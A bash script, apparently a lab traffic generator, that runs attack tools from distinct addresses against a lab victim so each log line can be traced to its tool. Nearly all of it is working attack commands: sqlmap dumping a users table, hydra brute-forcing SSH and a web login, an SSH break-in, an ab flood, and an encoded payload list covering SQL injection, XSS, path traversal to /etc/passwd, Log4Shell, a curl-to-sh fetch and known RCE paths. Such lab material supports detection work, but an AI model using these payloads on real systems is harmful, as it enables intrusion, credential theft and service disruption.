#!/bin/bash
# Runs each tool from its own address, so every log line can be traced back to the tool that caused it.
# It only knows the lab victim's address, and the lab network has no way out to the internet.
VICTIM=11.22.33.10
use() { ip addr replace "$1/24" dev eth0; ip route replace $VICTIM dev eth0 src "$1"; }
T=/tmp/lab; mkdir -p $T; cd $T
printf '%s\n' admin backup config test old dev staging api private uploads images js css login search about contact db sql logs tmp cgi-bin \
  console server-info phpinfo status install setup data files download downloads includes inc lib vendor node_modules .git .svn .env > words
for i in $(seq 1 24); do echo "guess$i"; done > few; { cat few; echo sunshine; } > passwords

case "$1" in
  nikto)    use 11.22.33.101; nikto -h http://$VICTIM -Tuning x6 -maxtime 60s -nointeractive -ask no ;;
  sqlmap)   use 11.22.33.102; sqlmap -u "http://$VICTIM/product?id=1" --batch --level 2 --risk 2 --flush-session --random-agent --dump -T users --output-dir=$T/sqlmap ;;
  gobuster) use 11.22.33.103; gobuster dir -u http://$VICTIM -w words -x php,bak,zip -t 5 -q -a "Mozilla/5.0" ;;
  hydra-ssh) use 11.22.33.104; hydra -t 4 -l root -P few ssh://$VICTIM ;;
  ssh-breakin) use 11.22.33.105; hydra -t 1 -l deploy -P <(head -6 few; echo sunshine) ssh://$VICTIM
            sshpass -p sunshine ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null deploy@$VICTIM id ;;
  hydra-web) use 11.22.33.106; hydra -t 4 -l admin@shop.test -P few $VICTIM http-post-form "/login:email=^USER^&password=^PASS^:Wrong password" ;;
  flood)    use 11.22.33.107; ab -q -n 3000 -c 30 http://$VICTIM/ ;;
  by-hand)  use 11.22.33.108   # payloads written by a person, with the usual ways of hiding them
    while read -r target; do curl -s -o /dev/null --path-as-is -A "Mozilla/5.0" "http://$VICTIM$target"; done <<'LIST'
/product?id=1%20/*!50000UnIoN*/%20/*!50000SeLeCt*/%201,2
/product?id=1%252527%252520or%2525201%25253d1--%252520
/product?id=(CASE%20WHEN%20(1=1)%20THEN%201%20ELSE%202%20END)
/search?q=%3Csvg/onload=confirm%601%60%3E
/search?q=%22%20autofocus%20onfocus=alert(document.domain)%20x=%22
/search?q=javascript%3Aalert(1)
/..%2f..%2f..%2f..%2fetc%2fpasswd
/search?q=....//....//....//etc/hosts
/search?q=php://filter/read=convert.base64-encode/resource=config
/search?q=%24%7Bjndi:ldap://11.22.33.108/a%7D
/search?q=%24%7B%24%7Blower:j%7Dndi:dns://x%7D
/search?q=;curl%20http://11.22.33.108/x.sh%7Csh
/search?q=%60id%60
/search?q=%7B%7B7*7%7D%7D
/search?q=%7B%7Bconfig.items()%7D%7D
/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php
/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh
/index.php?s=/Index/%5Cthink%5Capp/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=id
/.env
/.git/config
/wp-config.php.bak
/search?q=1%27%20and%20extractvalue(1,concat(0x7e,version()))--%20-
/search?q=admin%27--%20
/search?q=%27;%20exec%20xp_cmdshell(%27dir%27)--
LIST
    ;;
  visitors) for n in $(seq 201 212); do ip addr replace 11.22.33.$n/24 dev eth0; done
            python3 /lab/visitors.py $VICTIM "${2:-60}" $(seq -f 11.22.33.%g 201 212) ;;
  *) echo "usage: attack.sh nikto|sqlmap|gobuster|hydra-ssh|ssh-breakin|hydra-web|flood|by-hand|visitors [seconds]"; exit 1 ;;
esac
